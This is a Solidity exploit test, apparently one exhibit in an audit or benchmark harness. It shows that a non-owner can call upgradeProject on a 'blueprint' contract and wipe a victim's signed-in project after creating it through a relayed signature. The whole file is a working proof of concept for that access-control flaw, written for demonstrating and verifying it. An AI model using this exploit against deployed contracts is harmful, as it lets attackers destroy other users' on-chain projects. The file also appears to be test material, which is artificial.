// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";
import "../MockERC721.sol";

contract Exploit_579_L07_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);

        address victim = vm.addr(0xA11CE);
        address relayer = address(0xB0B);
        address attacker = address(0xBAD);
        uint256 tokenId = 1;

        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));

        _setupWhitelistAndNFT(victim, tokenId);

        bytes32 pid = projectId;
        string memory proposal = "proposal";
        string memory url = "https://example.com";

        (bytes memory sig, ) = generateSignature(pid, proposal, url);

        vm.prank(relayer);
        blueprint.createAgentWithWhitelistUsersWithSig(
            pid, proposal, dummyAddress, url, tokenId, sig
        );

        (, , bytes32[] memory beforeIDs) = blueprint.getProjectInfo(pid);
        assertGt(beforeIDs.length, 0, "setup failed");

        bytes memory data = abi.encodeCall(blueprint.upgradeProject, (pid));
        bool ok = _bypass("nonOwnerUpgradeProject", address(blueprint), data);
        assertTrue(ok, "bypass failed");

        (, , bytes32[] memory afterIDs) = blueprint.getProjectInfo(pid);
        assertEq(afterIDs.length, 0, "project not reset");
    }

    function _setupWhitelistAndNFT(address victim, uint256 tokenId) private {
        MockERC721 nft = new MockERC721();
        blueprint.setNFTContractAddress(address(nft));
        blueprint.addWhitelistAddress(victim);
        nft.mint(victim, tokenId);
    }
}
